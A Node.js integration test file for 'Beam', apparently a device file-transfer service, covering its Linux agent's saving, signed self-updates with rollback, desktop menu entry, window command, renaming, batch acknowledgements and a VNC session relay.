    const logged = fs.readFileSync(path.join(home, '.local', 'state', 'beam', 'beam.log'), 'utf8');
    assert.match(logged, /Text from Admin \(28 characters\)/);
    assert.ok(!logged.includes('4321'), 'never a message’s text in its log');
    // a `beam` command in a terminal there is the same device
    r = await cli(['devices'], { home });
    assert.match(r.out, /Garage Pi +linux +online +\(this computer\)/);

    // A newer build signed with another key: not installed (it looks when it connects).
    const bump = n => version.replace(/\d+$/, x => String(Number(x) + n));
    const as = v => source.replace(`\nconst VERSION = '${version}';\n`, `\nconst VERSION = '${v}';\n`);
    publishLinux(s.dist, as(bump(1)), bump(1), path.join(TMP, 'another-update-key.pem'));
    agent.child.kill();
    await agent.exited;
    agent = startAgent();
    await waitFor(() => agent.out.includes(`Didn't update to Beam for Linux ${bump(1)}: it isn't signed by whoever built this one`), 15000);
    assert.equal(fs.readFileSync(installed, 'utf8'), source, 'still the one it had');
    // One signed with its key: Beam tells it (app-update), it replaces itself and stops (its service starts it again).
    publishLinux(s.dist, as(bump(2)), bump(2));
    const code = await Promise.race([agent.exited, sleep(20000).then(() => 'still running')]);
    assert.equal(code, 0, agent.out.split('\n').slice(-4).join('\n'));
    assert.match(agent.out, new RegExp(`Updated to Beam for Linux ${bump(2).replace(/\./g, '\\.')}: starting again`));
    assert.equal(fs.readFileSync(installed, 'utf8'), as(bump(2)));
    agent = startAgent();
    await waitFor(async () => (await device()).appVersion === bump(2), 15000);
    assert.match(s.out, new RegExp(`Garage Pi now runs Beam ${bump(2).replace(/\./g, '\\.')}`));
  } finally {
    for (const run of runs) try { run.child.kill(); } catch {}
    await s.stop();
  }
});

// (Beam for Linux 1.6, the user's review of 2026-11-05, round D) The agent as Beam for Linux runs it, installed where
// linux/install.sh puts it: a save never holds its stream up (M31), a file too big for its disk waits unacknowledged, an
// update must run on this Node.js (M32), and a build that keeps stopping goes back to the one before and is never
// taken again.
test('Beam for Linux 1.6 (the review, round D): a slow save never holds the agent up, a file too big for its disk waits, an update must run here, a build that keeps stopping goes back', async () => {
  const s = await startServer('agent16', 8798);
  const runs = [];
  try {
    const K = s.key;
    const admin = app(K, 'admin000160', 'Admin');
    const home = homeDir('agent16');
    const root = path.join(TMP, 'agent16-root');
    fs.rmSync(root, { recursive: true, force: true });
    for (const [f, text] of Object.entries({ 'etc/os-release': 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nID=debian\n', 'etc/machine-id': '0123456789abcdef0123456789abcd16\n' })) {
      fs.mkdirSync(path.dirname(path.join(root, f)), { recursive: true });
      fs.writeFileSync(path.join(root, f), text);
    }
    buildLinux(s.dist);
    const source = fs.readFileSync(path.join(s.dist, 'beam-linux.js'), 'utf8');
    const version = /^const VERSION = '(.+)';$/m.exec(source)[1];
    const installed = path.join(home, '.local', 'share', 'beam', 'beam.js');
    fs.mkdirSync(path.dirname(installed), { recursive: true });
    fs.writeFileSync(path.join(path.dirname(installed), 'package.json'), '{ "type": "commonjs" }\n');
    fs.writeFileSync(installed, source);
    let r = await cli(['setup', `http://127.0.0.1:${s.port}/?key=${K}`, '--name', 'Shed Pi'], { home, env: { BEAM_APP: 'linux' } });
    assert.equal(r.code, 0, r.out);
    const id = cliConfig(home).deviceId;
    const saved = path.join(home, 'Downloads', 'Beam');
    const base = { HOME: home, USERPROFILE: home, XDG_STATE_HOME: path.join(home, '.local', 'state'), BEAM_TEST_LINUX_ROOT: root, BEAM_TEST_THROTTLED: 'throttled=0x0', BEAM_TEST_AGENT_PAUSE: '100' };
    const startAgent = (extra = {}) => {
      const child = spawn(process.execPath, [installed, 'agent', '--no-copy', '--no-notify'], { env: cleanEnv({ ...base, ...extra }), stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
      children.add(child);
      const run = { child, out: '', exited: new Promise(resolve => child.on('exit', code => { children.delete(child); resolve(code); })) };
      child.stdout.on('data', d => { run.out += d; });
      child.stderr.on('data', d => { run.out += d; });
      runs.push(run);
      return run;
    };
    const stopAgent = async run => { run.child.kill(); await run.exited; };
    const device = () => s.req('GET', '/api/devices', { headers: admin }).then(x => x.json.devices.find(d => d.id === id));
    const online = () => waitFor(async () => (await device())?.online, 15000, 200);
    const delivered = async item => (await s.req('GET', `/api/items/${item.id}`, { headers: admin })).json.delivered?.[id];
    const parts = () => (fs.existsSync(saved) ? fs.readdirSync(saved).filter(n => n.endsWith('.beam-part')) : []);

    // (M31) A save that takes its time (BEAM_TEST_SAVE_PAUSE holds it before its rename): the stream goes on being read,
    // so a request for the log and a text meanwhile are answered at once, and the file lands after.
    let agent = startAgent({ BEAM_TEST_SAVE_PAUSE: '5000' });
    await online();
    const slow = await upload(s, admin, 'slow save.bin', Buffer.alloc(64 * 1024, 7), { to: [id] });
    await waitFor(() => parts().length === 1, 10000);
    assert.match(parts()[0], /^slow save\.bin\.\d+\.beam-part$/, 'a part file of this process’s own');
    const t0 = Date.now();
    r = await post(s, `/api/devices/${id}/log`, {}, admin);
    assert.equal(r.status, 200, r.body);
    const text = await sendText(s, admin, 'while it saves', [id]);
    await waitFor(() => delivered(text), 3000);
    assert.ok(Date.now() - t0 < 4500 && parts().length === 1, 'answered while the file was still being saved');
    assert.ok((await device()).online, 'online all the while');
    await waitFor(() => delivered(slow), 15000);
    assert.equal(fs.readFileSync(path.join(saved, 'slow save.bin')).length, 64 * 1024);
    await stopAgent(agent);

    // A file too big for what's free (BEAM_TEST_FREE_BYTES: 64 KB above what a save leaves free): not saved, not
    // acknowledged (it waits for this computer), nothing written.
    agent = startAgent({ BEAM_TEST_FREE_BYTES: String(512 * 1024 * 1024 + 64 * 1024) });
    await online();
    const tight = await upload(s, admin, 'tight.bin', Buffer.alloc(128 * 1024, 1), { to: [id] });
    await waitFor(() => /Not saved: tight\.bin from Admin \(not enough room on this computer/.test(agent.out), 10000);
    await sleep(500);
    assert.ok(!(await delivered(tight)), 'not acknowledged');
    assert.ok(!fs.existsSync(path.join(saved, 'tight.bin')) && !parts().length, 'nothing written');
    await stopAgent(agent);

    // (M32) A build that Node.js can parse but that stops at once here: refused (`version` must say its version).
    const bump = n => version.replace(/\d+$/, x => String(Number(x) + n));
    const as = (v, extra = '') => source.replace(`\nconst VERSION = '${version}';\n`, `\nconst VERSION = '${v}';\n${extra}`);
    agent = startAgent();
    await online();
    publishLinux(s.dist, as(bump(1), "throw new Error('this build needs Node.js 99');\n"), bump(1));
    await waitFor(() => agent.out.includes(`Didn't update to Beam for Linux ${bump(1)}: it doesn't run on Node.js ${process.versions.node} here`), 15000);
    assert.match(agent.out, /this build needs Node\.js 99/);
    assert.equal(fs.readFileSync(installed, 'utf8'), source, 'still the one it had');

    // One that runs (`version` is right) but stops within seconds of every start: taken, the one before kept...
    const bad = as(bump(2), "if (process.argv[2] === 'agent') setTimeout(() => process.exit(3), 1500);\n");
    publishLinux(s.dist, bad, bump(2));
    assert.equal(await Promise.race([agent.exited, sleep(20000).then(() => 'still running')]), 0, agent.out.split('\n').slice(-4).join('\n'));
    assert.equal(fs.readFileSync(installed, 'utf8'), bad);
    assert.equal(fs.readFileSync(path.join(path.dirname(installed), 'beam.prev.js'), 'utf8'), source, 'the one before, kept');
    // ...and after three quick stops (the service starts it again each time), the fourth start goes back to it.
    for (let i = 1; i <= 3; i++) {
      agent = startAgent();
      assert.equal(await Promise.race([agent.exited, sleep(15000).then(() => 'still running')]), 3, `start ${i}: ${agent.out.split('\n').slice(-3).join('\n')}`);
    }
    agent = startAgent();
    assert.equal(await Promise.race([agent.exited, sleep(15000).then(() => 'still running')]), 0, agent.out.split('\n').slice(-3).join('\n'));
    assert.match(agent.out, new RegExp(`Beam for Linux ${bump(2).replace(/\./g, '\\.')} stopped 3 times within a minute of starting: back to ${version.replace(/\./g, '\\.')}`));
    assert.equal(fs.readFileSync(installed, 'utf8'), source, 'back to the one before');
    // The one before runs again, and never takes that build again, though Beam still offers it.
    agent = startAgent();
    await waitFor(async () => (await device())?.appVersion === version && (await device()).online, 15000, 200);
    await sleep(1500);
    assert.ok(!agent.out.includes(`Beam offers Beam for Linux ${bump(2)}`), agent.out);
    assert.equal(fs.readFileSync(installed, 'utf8'), source);
    assert.equal(agent.child.exitCode, null, 'still running');
  } finally {
    for (const run of runs) try { run.child.kill(); } catch {}
    await s.stop();
  }
});

// Beam for Linux 1.1: Beam in the menu of a Linux desktop. The agent writes the menu entry; `beam window` opens Beam's
// pages in a Chromium app window of its own (a Node.js script stands in for the browser here). On Linux (CI) the agent's
// clipboard and notifications run too, with stand-ins for wl-copy, notify-send and gdbus: never this PC's own.
test('Beam for Linux 1.1: Beam in the menu (once, kept up to date, not again once taken out), `beam window` (its own profile, a pairing link only the first time), and a text on the clipboard never holds the agent up', async () => {
  const s = await startServer('window11', 8799);
  const runs = [];
  try {
    const K = s.key;
    const admin = app(K, 'admin000111', 'Admin');
    const home = homeDir('window11');
    // A / with a desktop to sign in to (Raspberry Pi OS with a desktop has labwc's)
    const root = path.join(TMP, 'desktop-root');
    fs.rmSync(root, { recursive: true, force: true });
    for (const [f, text] of Object.entries({
      'etc/os-release': 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nID=debian\n',
      'etc/machine-id': 'fedcba9876543210fedcba9876543210\n',
      'usr/share/wayland-sessions/labwc.desktop': '[Desktop Entry]\nName=labwc\n',
    })) {
      fs.mkdirSync(path.dirname(path.join(root, f)), { recursive: true });
      fs.writeFileSync(path.join(root, f), text);
    }
    const share = path.join(home, '.local', 'share');
    const installed = path.join(share, 'beam', 'beam.js');
    fs.mkdirSync(path.dirname(installed), { recursive: true });
    fs.writeFileSync(path.join(path.dirname(installed), 'package.json'), '{ "type": "commonjs" }\n');
    fs.copyFileSync(path.join(ROOT, 'cli', 'beam.js'), installed);
    let r = await cli(['setup', `http://127.0.0.1:${s.port}/?key=${K}`, '--name', 'Desk Pi'], { home, env: { BEAM_APP: 'linux' } });
    assert.equal(r.code, 0, r.out);
    const id = cliConfig(home).deviceId;

    const onLinux = process.platform === 'linux';
    const bin = path.join(TMP, 'window11-bin'); // wl-copy, notify-send
    const bin2 = path.join(TMP, 'window11-bin2'); // wl-copy, gdbus: a desktop without notify-send
    const clip = path.join(TMP, 'window11-clipboard.txt');
    const shown = path.join(TMP, 'window11-notifications.txt');
    for (const dir of [bin, bin2]) { fs.rmSync(dir, { recursive: true, force: true }); fs.mkdirSync(dir); }
    fs.rmSync(shown, { force: true });
    if (onLinux) {
      // wl-copy goes on in the background holding the error output it was given, as the real one does
      const wlCopy = `#!/bin/sh\nPATH=/usr/bin:/bin\ncat > '${clip}'\n( sleep 30 ) &\nexit 0\n`;
      for (const dir of [bin, bin2]) fs.writeFileSync(path.join(dir, 'wl-copy'), wlCopy, { mode: 0o755 });
      fs.writeFileSync(path.join(bin, 'notify-send'), `#!/bin/sh\nprintf 'notify-send %s\\n' "$*" >> '${shown}'\n`, { mode: 0o755 });
      fs.writeFileSync(path.join(bin2, 'gdbus'), `#!/bin/sh\nprintf 'gdbus %s\\n' "$*" >> '${shown}'\n`, { mode: 0o755 });
    }
    const agentEnv = (extra = {}) => cleanEnv({
      HOME: home, USERPROFILE: home, XDG_STATE_HOME: path.join(home, '.local', 'state'), XDG_DATA_HOME: share,
      BEAM_TEST_LINUX_ROOT: root, BEAM_TEST_THROTTLED: 'throttled=0x0', BEAM_TEST_AGENT_PAUSE: '100',
      ...(onLinux && { PATH: `${bin}:${process.env.PATH}`, WAYLAND_DISPLAY: 'wayland-test' }), ...extra,
    });
    const startAgent = (env = agentEnv()) => {
      // (here on Windows: no clipboard or notifications, which would be this PC's own)
      const child = spawn(process.execPath, [installed, 'agent', ...(onLinux ? [] : ['--no-copy', '--no-notify'])], { env, stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
      children.add(child);
      const run = { child, out: '', exited: new Promise(resolve => child.on('exit', code => { children.delete(child); resolve(code); })) };
      child.stdout.on('data', d => { run.out += d; });
      child.stderr.on('data', d => { run.out += d; });
      runs.push(run);
      return run;
    };
    const stop = async run => { run.child.kill(); await run.exited; };
    const entryFile = path.join(share, 'applications', 'beam.desktop');
    const icon = path.join(share, 'beam', 'beam.svg');
    const read = f => { try { return fs.readFileSync(f, 'utf8'); } catch { return null; } };

    // Its first start puts Beam in the menu, with Beam's icon.
    let agent = startAgent();
    await waitFor(() => agent.out.includes('Connected'), 15000);
    const entry = read(entryFile);
    assert.ok(entry?.startsWith('# Beam for Linux'), entry);
    assert.match(entry, /^\[Desktop Entry\]$/m);
    assert.match(entry, /^Name=Beam$/m);
    assert.match(entry, /^Exec=.*\bbeam"? window --toast$/m);
    assert.ok(entry.includes(`\nIcon=${icon}\n`), entry);
    assert.match(entry, /^Categories=Network;FileTransfer;$/m);
    assert.match(read(icon), /^<svg /);
    assert.match(agent.out, /Put Beam in the menu \(Internet → Beam/);

    if (onLinux) {
      // A text goes on the clipboard (wl-copy stays on holding it), and what comes next is received at once all the same.
      const t = await sendText(s, admin, 'paste me on the Pi', [id]);
      const f = await upload(s, admin, 'after.txt', Buffer.from('right after the text'), { to: [id] });
      await waitFor(async () => (await s.req('GET', `/api/items/${f.id}`, { headers: admin })).json.delivered?.[id], 10000);
      assert.ok((await s.req('GET', `/api/items/${t.id}`, { headers: admin })).json.delivered?.[id], 'the text too');
      assert.equal(read(clip), 'paste me on the Pi');
      assert.equal(read(path.join(home, 'Downloads', 'Beam', 'after.txt')), 'right after the text');
      await waitFor(() => (read(shown) || '').includes(`notify-send -a Beam -i ${icon} Copied from Admin paste me on the Pi`), 5000);
    }

    // An older entry of its own is brought up to date (on Linux: on a desktop without notify-send, which gdbus stands in
    // for); someone else's beam.desktop is left alone.
    await stop(agent);
    fs.writeFileSync(entryFile, '# Beam for Linux: an older one\n[Desktop Entry]\nName=Beam\nExec=beam\n');
    agent = startAgent(agentEnv(onLinux ? { PATH: bin2 } : {}));
    await waitFor(() => read(entryFile) === entry, 15000);
    if (onLinux) {
      await waitFor(() => agent.out.includes('Connected'), 15000);
      await sendText(s, admin, 'shown through gdbus', [id]);
      await waitFor(() => (read(shown) || '').includes('gdbus call --session --dest org.freedesktop.Notifications --object-path /org/freedesktop/Notifications'
        + ` --method org.freedesktop.Notifications.Notify 'Beam' 0 '${icon}' 'Copied from Admin' 'shown through gdbus' [] {} -1`), 10000);
    }
    await stop(agent);
    fs.writeFileSync(entryFile, '[Desktop Entry]\nName=Beam (another one)\n');
    agent = startAgent();
    await waitFor(() => agent.out.includes('Connected'), 15000);
    assert.equal(read(entryFile), '[Desktop Entry]\nName=Beam (another one)\n');
    // Taken out of the menu by hand: it stays out.
    await stop(agent);
    fs.rmSync(entryFile);
    agent = startAgent();
    await waitFor(() => agent.out.includes('Connected'), 15000);
    assert.equal(read(entryFile), null);
    await stop(agent);

    // `beam window`: the browser in app mode with a profile of Beam's own; the first time a pairing link, which signs it in.
    const browserLog = path.join(TMP, 'window11-browser.txt');
    const stub = path.join(TMP, 'window11-browser.js');
    fs.writeFileSync(stub, `require('fs').appendFileSync(${JSON.stringify(browserLog)}, JSON.stringify(process.argv.slice(2)) + '\\n');\n`);
    fs.rmSync(browserLog, { force: true });
    const opened = async (args = []) => {
      const before = (read(browserLog) || '').split('\n').filter(Boolean).length;
      const res = await cli(['window', ...args], { home, env: { BEAM_TEST_LINUX_ROOT: root, BEAM_TEST_BROWSER: stub, WAYLAND_DISPLAY: 'wayland-test' } });
      assert.equal(res.code, 0, res.out);
      assert.equal(res.out, '', 'nothing to say when it worked');
      await waitFor(() => (read(browserLog) || '').split('\n').filter(Boolean).length > before, 10000);
      return JSON.parse(read(browserLog).split('\n').filter(Boolean).at(-1));
    };
    const profile = path.join(share, 'beam', 'window');
    let args = await opened();
    const key = /^--app=http:\/\/127\.0\.0\.1:\d+\/\?key=(bp_[A-Za-z0-9_-]+)$/.exec(args[0])?.[1];
    assert.ok(key, args[0]);
    assert.deepEqual(args.slice(1), [`--user-data-dir=${profile}`, '--class=Beam', '--no-first-run', '--no-default-browser-check', '--password-store=basic', '--window-size=1000,720']);
    assert.ok(fs.statSync(profile).isDirectory());
    r = await s.req('GET', `/?key=${key}`);
    assert.equal(r.status, 302, 'the link signs the window in');
    assert.match(cookieValue(r) || '', /^bt_/);
    // (1.23.1) The window's page, on the same machine as the Linux app: its first answer makes it that device, in the
    // body as in X-Beam-You (the body used to say the page's own id, and the page took that one back).
    const page = await s.req('GET', '/api/me', { headers: { ...cookie(cookieValue(r), 'pagewindow01'), 'X-Beam-Device-Id': 'pagewindow01', 'X-Beam-Platform': 'web' } });
    assert.deepEqual([page.status, page.json.you, page.headers['x-beam-you']], [200, id, id], 'the window is this computer’s device');
    assert.ok(!(await s.req('GET', '/api/devices', { headers: admin })).json.devices.some(d => d.id === 'pagewindow01'), 'not a device of its own');
    args = await opened();
    assert.equal(args[0], `--app=http://127.0.0.1:${s.port}/`, 'signed in already: no link');
    assert.ok(!args.includes('--window-size=1000,720'), 'the window keeps the size it was given');
    args = await opened(['--sign-in']);
    assert.match(args[0], /\/\?key=bp_/, '--sign-in: a new link');
  } finally {
    for (const run of runs) try { run.child.kill(); } catch {}
    await s.stop();
  }
});

test('1.23.2 Beam for Linux renamed from its window: the name sticks over the app’s old one, the app keeps it (1.2.1, when it next connects or at once), then names itself again', async () => {
  const s = await startServer('rename1232', 8799);
  const runs = [];
  try {
    const admin = app(s.key, 'admin000111', 'Admin');
    const home = homeDir('rename1232');
    const root = path.join(TMP, 'rename-root');
    fs.rmSync(root, { recursive: true, force: true });
    for (const [f, text] of Object.entries({ 'etc/os-release': 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nID=debian\n', 'etc/machine-id': '0123456789abcdef0123456789abcdef\n' })) {
      fs.mkdirSync(path.dirname(path.join(root, f)), { recursive: true });
      fs.writeFileSync(path.join(root, f), text);
    }
    const installed = path.join(home, '.local', 'share', 'beam', 'beam.js');
    fs.mkdirSync(path.dirname(installed), { recursive: true });
    fs.writeFileSync(path.join(path.dirname(installed), 'package.json'), '{ "type": "commonjs" }\n');
    fs.copyFileSync(path.join(ROOT, 'cli', 'beam.js'), installed);
    let r = await cli(['setup', `http://127.0.0.1:${s.port}/?key=${s.key}`, '--name', 'Pi'], { home, env: { BEAM_APP: 'linux' } });
    assert.equal(r.code, 0, r.out);
    const { deviceId: id, key } = cliConfig(home);
    const nameNow = async () => (await s.req('GET', '/api/devices', { headers: admin })).json.devices.find(d => d.id === id)?.name;
    // The window: a page Beam took for the Pi (its requests are the Pi's, as a browser's).
    const windowPage = { Authorization: `Bearer ${key}`, 'X-Beam-Device-Id': id, 'X-Beam-Device': 'Chrome on raspberrypi', 'X-Beam-Platform': 'web' };
    const rename = (name, headers = windowPage) => s.req('PUT', '/api/devices/me/name', { headers: json(headers), body: JSON.stringify({ name }) });
    await s.req('GET', '/api/me', { headers: windowPage });
    assert.equal(await nameNow(), 'Pi', 'a page that’s part of the app never renames it by its requests');

    // Renamed while its app is away: the new name at once, over what the app (an older one) still says.
    r = await rename('  Shop Pi  ');
    assert.deepEqual([r.status, r.json], [200, { name: 'Shop Pi' }]);
    assert.equal(await nameNow(), 'Shop Pi');
    r = await cli(['status'], { home });
    assert.equal(r.code, 0, r.out);
    assert.equal(await nameNow(), 'Shop Pi', 'the app’s old name doesn’t win');

    // Its app (1.2.1) hears it when it connects, keeps it, and says it from then on.
    const agentEnv = cleanEnv({ HOME: home, USERPROFILE: home, XDG_STATE_HOME: path.join(home, '.local', 'state'), BEAM_TEST_LINUX_ROOT: root, BEAM_TEST_THROTTLED: 'throttled=0x0', BEAM_TEST_AGENT_PAUSE: '100' });
    const child = spawn(process.execPath, [installed, 'agent', '--no-copy', '--no-notify'], { env: agentEnv, stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
    children.add(child);
    const agent = { child, out: '', exited: new Promise(resolve => child.on('exit', code => { children.delete(child); resolve(code); })) };
    child.stdout.on('data', d => { agent.out += d; });
    child.stderr.on('data', d => { agent.out += d; });
    runs.push(agent);
    await waitFor(() => cliConfig(home).device === 'Shop Pi', 15000);
    // (its log line comes a moment after the file: on one core it once wasn't there yet)
    await waitFor(() => /This computer is called Shop Pi in Beam now/.test(agent.out), 5000);
    // And at once while it's connected.
    r = await rename('Pi at the office');
    assert.equal(r.status, 200);
    await waitFor(() => cliConfig(home).device === 'Pi at the office', 10000);
    assert.equal(await nameNow(), 'Pi at the office');
    // The app having said it, its own name counts again (here: the command line's, for this one run). Its next request
    // says it: here the answer to a log request. (1.25.4: on CI's runner the status report it sends after a rename was
    // once a report already on its way with the name before, so it never said the new one in time.)
    r = await post(s, `/api/devices/${id}/log`, {}, admin);
    assert.equal(r.status, 200, r.body);
    await waitFor(async () => (await cli(['status'], { home, env: { BEAM_DEVICE: 'Pi Three' } })).code === 0 && await nameNow() === 'Pi Three', 10000, 300);

    // Only a Beam for Linux computer is renamed here.
    r = await rename('Not me', admin);
    assert.equal(r.status, 400);
    assert.match(r.json.error, /Only a computer with Beam for Linux/);
    r = await rename('   ');
    assert.equal(r.status, 400);
    assert.ok(!(await s.req('GET', '/api/devices', { headers: admin })).json.devices.some(d => d.name === 'Not me'));
  } finally {
    for (const run of runs) try { run.child.kill(); } catch {}
    await s.stop();
  }
});

// ---------------------------------------------------------------- 1.23 control of a Linux computer
// Sessions of kind vnc: the computer's own VNC server (wayvnc) relayed by the server between two WebSockets, the
// viewer's and the computer's Beam for Linux's (rcSetup's fake tailnet; the relay's frames from lib/websocket.js).

const wsLib = require(path.join(ROOT, 'lib', 'websocket.js'));
const sitesLib = require(path.join(ROOT, 'lib', 'sites.js')); // (1.34.1)

// A WebSocket of the test's own (a client's masked frames), answering pings: what comes in collects in `data`.
function wsOpen(port, route, headers = {}) {
  return new Promise(resolve => {
    const key = crypto.randomBytes(16).toString('base64');
    const req = http.request({ host: '127.0.0.1', port, path: route, headers: { ...headers, Connection: 'Upgrade', Upgrade: 'websocket', 'Sec-WebSocket-Version': '13', 'Sec-WebSocket-Key': key } });
    req.on('response', res => {
      let body = '';
      res.on('data', d => { body += d; });
      res.on('end', () => { let json = {}; try { json = JSON.parse(body); } catch {} resolve({ status: res.statusCode, body, json }); });
    });
    req.on('upgrade', (res, socket, head) => {
      const reader = new wsLib.FrameReader({ masked: false, max: 64 << 20 });
      const mask = () => crypto.randomBytes(4);
      const c = {
        status: 101, accept: res.headers['sec-websocket-accept'] === wsLib.acceptKey(key), protocol: res.headers['sec-websocket-protocol'],
        socket, data: Buffer.alloc(0), closed: null, ended: false,
        send: buf => socket.write(wsLib.frame(wsLib.OP.binary, Buffer.from(buf), mask())),
        close: (code = 1000) => socket.write(wsLib.closeFrame(code, '', mask())),
      };
      const onData = chunk => {
        for (const f of reader.push(chunk)) {
          if (f.opcode === wsLib.OP.ping) socket.write(wsLib.frame(wsLib.OP.pong, f.payload, mask()));
          else if (f.opcode === wsLib.OP.close) c.closed = { code: f.payload.length >= 2 ? f.payload.readUInt16BE(0) : 1005, reason: f.payload.subarray(2).toString() };
          else if (f.opcode <= 2) c.data = Buffer.concat([c.data, f.payload]);
        }
      };
      socket.on('data', onData);
      socket.on('error', () => {});
      socket.on('close', () => { c.ended = true; });
      if (head.length) onData(head);
      resolve(c);
    });
    req.on('error', err => resolve({ status: 0, error: err.message }));
    req.end();
  });
}

test('1.23.4 speed round: many items acknowledged in one request; a device’s last-seen time alone is saved at most every 10 minutes, and on a stop', async () => {
  const s = await startServer('speed1234', 8799);
  let ev = null;
  try {
    const K = s.key;
    const laptop = app(K, 'laptop12340', 'Laptop');
    const phone = app(K, 'phone123400', 'Phone', 'android');
    // Last seen: the new device is saved at once, a later request alone isn't, a stop saves it.
    await s.req('GET', '/api/me', { headers: phone });
    const onDisk = () => { try { return JSON.parse(fs.readFileSync(path.join(s.data, 'devices.json'), 'utf8')).phone123400?.lastSeen || 0; } catch { return 0; } };
    await waitFor(() => onDisk() > 0);
    const saved = onDisk();
    await sleep(1100);
    await s.req('GET', '/api/me', { headers: phone });
    await sleep(1500);
    assert.equal(onDisk(), saved, 'not saved for the last-seen time alone');
    const live = (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(d => d.id === 'phone123400').lastSeen;
    assert.ok(live > saved, `${live} > ${saved}`);

    // Acknowledged together: only the ones that exist, each once (one update event each), never to its sender.
    const ids = [];
    for (let i = 0; i < 5; i++) ids.push((await sendText(s, laptop, `seen ${i}`, ['phone123400'])).id);
    ev = await openEvents(s.port, laptop);
    await sleep(200);
    const ack = body => s.req('POST', '/api/items/ack', { headers: json(phone), body: JSON.stringify(body) });
    let r = await ack({ ids: [...ids, ids[0], '0123456789abcdef', 'nonsense'] });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(Object.keys(r.json.delivered).sort(), [...ids].sort(), 'the ones that exist');
    assert.ok(ids.every(id => r.json.delivered[id].phone123400 > 0));
    const updates = () => ev.events.filter(e => e.event === 'update' && e.data.delivered?.phone123400).length;
    await waitFor(() => updates() === 5);
    r = await ack({ ids });
    assert.equal(r.status, 200);
    await sleep(300);
    assert.equal(updates(), 5, 'acknowledged again: nothing new to say');
    r = await s.req('POST', '/api/items/ack', { headers: json(laptop), body: JSON.stringify({ ids: [ids[0]] }) });
    assert.equal(r.json.delivered[ids[0]].laptop12340, undefined, 'not delivered to its own sender');
    for (const body of ['{}', '{"ids":"x"}', '{"ids":[1]}', JSON.stringify({ ids: Array(1001).fill('a') })]) {
      assert.equal((await s.req('POST', '/api/items/ack', { headers: json(phone), body })).status, 400, body);
    }
    ev.close();

    const stop = await runNode(['stop'], serverEnv(8799, s.dir));
    assert.equal(stop.code, 0, stop.out);
    assert.equal(await Promise.race([s.exited, sleep(8000).then(() => 'still running')]), 0);
    assert.ok(onDisk() >= live, 'saved on a stop');
  } finally { ev?.close(); await s.stop(); }
});

test('1.23 Control for a Linux computer: a vnc session relayed between the viewer and the computer’s Beam for Linux; who may join; either side ending; the computer’s own words reach the viewer', async () => {
  const t = await rcSetup('vnc123');
  try {
    const { s, laptop, pc, phone, status, rc } = t;
    const pi = app(t.K, 'rcpi0000123', 'Desk Pi', 'linux', { ...from('100.64.91.30'), 'X-Beam-App-Version': '1.2.0', 'X-Beam-Profile': 'e5e5e5e5e5e5e5e5' });
    const oldPi = app(t.K, 'rcpiold0123', 'Old Pi', 'linux', { ...from('100.64.91.31'), 'X-Beam-App-Version': '1.1.0', 'X-Beam-Profile': 'f7f7f7f7f7f7f7f7' });
    for (const h of [pi, oldPi]) await s.req('GET', '/api/me', { headers: h });
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('vnc'));
    assert.equal((await status(pi, { remoteControl: true })).status, 204);
    await status(oldPi, { remoteControl: true });
    await status(pc, { remoteControl: true, locked: false });
    const dev = async id => (await s.req('GET', '/api/devices', { headers: laptop })).json.devices.find(d => d.id === id);
    assert.equal((await dev('rcpi0000123')).can.remoteControl, true, 'Beam for Linux 1.2 with remote control on');
    assert.equal((await dev('rcpiold0123')).can.remoteControl, false, 'not before Beam for Linux 1.2');
    const start = (h, device, kind) => rc('POST', 'sessions', h, { device, ...(kind && { kind }) });
    let r = await start(laptop, 'rcpi0000123');
    assert.deepEqual([r.status, r.json.reason], [409, 'vnc'], 'the PCs’ viewer hears to move over');
    assert.equal((await start(laptop, 'rcdesk00001', 'vnc')).status, 400, 'vnc is for Linux computers');
    r = await start(laptop, 'rcpiold0123', 'vnc');
    assert.deepEqual([r.status, r.json.reason], [409, 'not-allowed']);
    assert.match(r.json.error, /needs Beam for Linux 1\.2\.0 or later/);

    // A session: the computer hears it (kind vnc) on its own stream.
    const piEv = await openEvents(s.port, pi, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background');
    for (const e of [piEv, lapEv]) await e.wait('hello');
    r = await start(laptop, 'rcpi0000123', 'vnc');
    assert.equal(r.status, 201, r.body);
    const id = r.json.id;
    assert.equal((await piEv.wait('rc-request', d => d.id === id, 1000)).data.kind, 'vnc');
    // The relay: a sign-in, one of the two parties, Beam's own pages for a cookie, a WebSocket to that path only.
    const route = `/api/rc/sessions/${id}/vnc`;
    assert.equal((await wsOpen(s.port, route, from('100.64.91.2'))).status, 401);
    assert.equal((await wsOpen(s.port, route, phone)).status, 404, 'not a party');
    assert.equal((await wsOpen(s.port, route, { ...cookie(t.K), Origin: 'https://evil.example' })).status, 403, 'a cookie from another site');
    assert.equal((await wsOpen(s.port, `/api/rc/sessions/${id}/other`, laptop)).status, 400);
    assert.equal((await s.req('GET', route, { headers: laptop })).status, 404, 'a plain GET isn’t one');
    // The viewer first (noVNC asks for "binary"), then the computer: each gets what the other sends, in order.
    const viewer = await wsOpen(s.port, route, { ...laptop, 'Sec-WebSocket-Protocol': 'binary' });
    assert.deepEqual([viewer.status, viewer.accept, viewer.protocol], [101, true, 'binary']);
    assert.equal((await rc('POST', `sessions/${id}/lease`, pi)).status, 200);
    const host = await wsOpen(s.port, route, pi);
    assert.equal(host.status, 101);
    host.send('RFB 003.008\n');
    await waitFor(() => viewer.data.toString() === 'RFB 003.008\n', 3000);
    viewer.send('RFB 003.008\n');
    await waitFor(() => host.data.toString() === 'RFB 003.008\n', 3000);
    const screenful = crypto.randomBytes(300_000);
    for (let i = 0; i < screenful.length; i += 65536) host.send(screenful.subarray(i, i + 65536));
    await waitFor(() => viewer.data.length === 12 + screenful.length, 5000);
    assert.ok(viewer.data.subarray(12).equals(screenful), 'a screenful, whole and in order');
    assert.equal((await rc('GET', 'sessions', laptop)).json.sessions.find(x => x.id === id).state, 'live');
    await sleep(2500); // (the server pings both every second here; they answer)
    assert.ok(!viewer.ended && !host.ended, 'still on after the pings');
    // The viewer leaves: the session ends (stopped, by it) and the computer's side is closed.
    viewer.close();
